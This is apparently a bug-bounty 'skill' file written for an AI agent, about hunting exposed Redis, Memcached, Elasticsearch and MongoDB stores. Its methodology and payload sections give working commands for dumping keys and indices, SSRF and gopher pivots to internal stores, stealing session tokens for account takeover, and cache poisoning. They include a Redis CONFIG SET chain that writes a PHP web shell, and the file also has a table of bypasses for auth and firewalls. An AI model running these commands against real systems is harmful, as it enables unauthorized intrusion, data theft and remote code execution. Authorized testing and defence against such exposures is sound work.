---
name: hunt-insecure-cache-store
sources: github, hackerone_public, portswigger_research
description: "Hunt insecure data-store exposure chains — unauthenticated Redis, Memcached, Elasticsearch, and other cache/NoSQL services exposed to the internet or reachable via SSRF, leading to session hijack, cache poisoning, data theft, or RCE (Redis Lua/EVAL, master-replica). Covers direct internet exposure, cloud misconfig (open security groups), and SSRF-to-store pivots. Use when recon reveals unusual ports (6379, 11211, 9200, 27017), an SSRF that can reach internal hosts, or open cloud security groups."
---
> ## READ COMPLETENESS (MANDATORY)
> This file may exceed the ~50 KB reader limit and be shown truncated.
> If the content below stops abruptly (or you cannot see the END-OF-SKILL
> marker at the bottom), continue reading from the cutoff via `offset`/`limit`
> until you reach that marker. Never test/payload/report before you have seen it.


# HUNT-INSECURE-CACHE-STORE — Exposed Redis / Memcached / Elasticsearch / NoSQL

## Crown Jewel Targets

These stores are goldmines when reachable because they hold sessions, cached auth tokens, and application state:

- **Redis (6379)** — unauthenticated = read/modify any cache: session IDs, API keys, rate-limit counters, feature flags; full control via Lua `EVAL` (Lua sandbox escapes → RCE on old versions), config rewrite, master-replica takeover
- **Memcached (11211)** — no auth by design; read/overwrite cached responses (cache poisoning), sessions stored there
- **Elasticsearch (9200)** — `/_cat/indices`, `/_search` over all data if no auth: user records, logs, PII
- **MongoDB (27017)** — no-auth instances leak entire databases
- **CouchDB (5984)** — `/_all_dbs`, `_users` without auth
- **RabbitMQ (5672/15672)** — guest/guest management UI
- **How reached:** direct internet exposure, misconfigured security groups/cloud buckets, or **SSRF pivot** (an SSRF in the web app reaches the internal store)

## Attack Surface Signals

```
Nmap/Shodan: open 6379, 11211, 9200, 27017, 5984, 15672
Open security group / firewall on cloud
A web SSRF endpoint that can fetch internal IPs:ports
Response on SSRF: Redis "ERR wrong number", ES JSON, Memcached "VALUE"
App behavior hints: caching layer (X-Cache headers), session keys in Redis
Loose CORS on the store (es.example:9200 with Access-Control-Allow-Origin: *)
```

## Step-by-Step Hunting Methodology

1. **Confirm exposure.** From the internet or via SSRF, reach the store:
   ```bash
   # Redis
   echo -e "PING" | nc -w3 <ip> 6379     # +PONG = unauthenticated
   # Memcached
   printf 'stats\r\n' | nc -w3 <ip> 11211
   # Elasticsearch
   curl -s <ip>:9200/_cat/indices?v
   # MongoDB
   nmap --script mongodb-info -p 27017 <ip>
   ```

2. **Determine auth state.** Try the default/empty credential; check if `requirepass` is set (Redis `AUTH` fails), or ES has security on (401). If auth is on, note the version for credential-rotation paths, else you have full access.

3. **Map the data.** What's actually stored?
   - Redis: `KEYS *`, `INFO`, `CONFIG GET *` (check `protected-mode`, `save`, `dir`, `dbfilename`), look for `session:*`, `token:*`, `user:*`
   - ES: `/_cat/indices`, then `/_search?size=1` per index; look for logs, users, tokens
   - Memcached: `stats items`, `stats cachedump <slab> 0` to enumerate keys, `get <key>`

4. **Extract high-value keys.** Session IDs (`PHPSESSID:*`, `sess:*`, `session:*`), OAuth tokens, reset tokens, JWTs. If the app reads sessions from Redis, a stolen session key = full ATO.

5. **Escalate to write/RCE where possible.**
   - **Redis:** use `EVAL`/Lua to probe for script execution; on older versions (pre-7.0 with no ACL, vulnerable `redis` command, or `CONFIG SET dir/dbfilename` + cron/ssh-key/webshell write) chain to RCE. Even without RCE, `SET` a poisoned cache value.
   - **Memcached:** overwrite cached responses to inject content (cache poisoning → phishing/XSS for other users).
   - **ES:** no direct RCE, but data theft is often enough; check for writable scripts on old versions.

6. **Chain through the app.** Use the store to:
   - Hijack a live session (read `session:xyz`, replay in browser)
   - Poison a cached page (edit the cached HTML/token)
   - Extract user PII for a data-exposure report

## Payload & Detection Patterns

```bash
# Redis unauthenticated probe + data pull
echo -e "INFO\r\nKEYS *\r\n" | nc -w3 <ip> 6379

# Redis CONFIG / write path (RCE chain on vulnerable versions)
redis-cli -h <ip> CONFIG SET dir /var/www/html
redis-cli -h <ip> CONFIG SET dbfilename shell.php
redis-cli -h <ip> SET shell '<?php system($_GET["c"]);?>'
redis-cli -h <ip> SAVE

# Memcached stats + enumerate keys
printf 'stats\r\nstats items\r\n' | nc -w3 <ip> 11211

# Elasticsearch — find and dump indices
curl -s http://<ip>:9200/_cat/indices?v
curl -s http://<ip>:9200/users/_search?size=5

# MongoDB unauthenticated
mongosh --host <ip> --port 27017 --eval 'db.adminCommand({listDatabases:1})'
```

```bash
# SSRF pivot: reach the store through the app's SSRF
curl -s "https://target.com/fetch?url=http://<internal-ip>:9200/_cat/indices"
curl -s "https://target.com/fetch?url=gopher://<internal-ip>:6379/_INFO%0d%0a"   # gopher to Redis
```

## Common Root Causes

1. **Store bound to 0.0.0.0 with no authentication** (Redis `protected-mode no`, `requirepass` unset; ES `xpack.security` disabled; Memcached has no auth at all).
2. **Cloud security groups open to 0.0.0.0/0** on the store's port.
3. **Internal services reachable through the web app's SSRF** (no internal-IP filtering).
4. **Default admin credentials** (RabbitMQ guest/guest, ES admin/admin, Mongo no-auth).
5. **Caches holding sensitive data unencrypted** (session tokens, JWTs, API keys).
6. **Old Redis (pre-7) with Lua sandbox escapes and unprotected `CONFIG SET`**.

## Bypass Techniques

| Defense | Bypass |
|---------|--------|
| Redis requires AUTH (password set) | Look for the password in the app's config/env leak, source repos, or error messages; try common defaults; check if an older unauthenticated replica port is open |
| Cloud security group blocks direct internet | Reach via SSRF (gopher/HTTP to internal IP), or via another exposed app that proxies |
| ES behind reverse proxy with basic auth | Check if `/` is protected but `/_search` is proxied/whitelisted; CORS + browser-based access if Access-Control-Allow-Origin: * |
| Firewalled on the public interface | Scan for alternate interfaces / IPv6 / second NIC / misconfigured load balancer |
| Store bound to localhost only | Find a local port-forward (SSRF, web shell, cloud metadata granting access to the instance) |
| Memcached protected by network ACL | Look for UDP reflection/exfiltration channels or a misconfigured CDN/origin caching the store |

## Gate 0 Validation

1. **Confirmed unauthenticated access.** Show a real command returning data (PING→+PONG, `KEYS *`, `/_cat/indices`, cachedump) — not just an open port.
2. **Is the data/impact real?** Stolen session tokens, PII dumps, or a write that changes application behavior. An empty or default Redis with no sensitive data is Low/Informational.
3. **Can you chain to ATO/RCE?** Reading a live session key and replaying it, or a confirmed Lua/CONFIG RCE path, elevates severity to Critical.
4. **Reproduce safely:** don't run destructive `FLUSHALL`/`SAVE` on a production store without explicit authorization; read-only proof is usually enough for the finding.

## Real Impact Examples

**Exposed Redis with sessions → mass ATO:** A startup's Redis was bound to 0.0.0.0 with `protected-mode no`. An attacker enumerated `session:*` keys, replayed a privileged user's session, and gained admin. Critical.

**ES without auth → PII dump:** An Elasticsearch on 9200 with `xpack.security` disabled exposed a user database and search logs. Full data exposure, Critical/High.

**SSRF → internal Memcached cache poisoning:** An SSRF in the app reached an internal Memcached; the attacker overwrote a cached page with a phishing payload served to other users. High (chained).

## Related Skills & Chains

- **`hunt-ssrf`** — the most common entry to internal stores; use the SSRF skill's payloads to pivot to Redis/ES/Mongo.
- **`hunt-ssrf-cloud`** — if the store sits next to cloud metadata, chain metadata credential theft.
- **`hunt-cache-poison`** — cache poisoning via Memcached/Redis write is the store variant of web cache poisoning.
- **`hunt-cloud-misconfig`** — open security groups are the cloud root cause; cross-reference S3/bucket exposure patterns.
- **`hunt-session`** — session theft via cache read is a session-management chain.
- **`triage-validation`** — confirm real access + real data; an empty default Redis is a false-positive-prone class.

## Validation Subagent

Before logging a finding, spawn a dedicated subagent to independently confirm exploitability:

1. Pass all evidence (store type/version, reach path, auth state, extracted data or write proof) to the subagent.
2. The subagent must independently reproduce unauthenticated read (and, if claimed, write/RCE) — not restate the hypothesis.
3. Verify the sensitive nature of the data actually stored and the reachability (internet vs SSRF-only) for accurate severity.
4. Only after validation succeeds, capture evidence, assign severity, and log the finding.

This gate prevents false positives, hallucinated impact, and non-reproducible findings from entering the report.

---

<!-- END-OF-SKILL v1.0 — If you cannot see this marker, you did NOT read the full file. Continue reading (offset/limit) until you reach it before any testing. -->


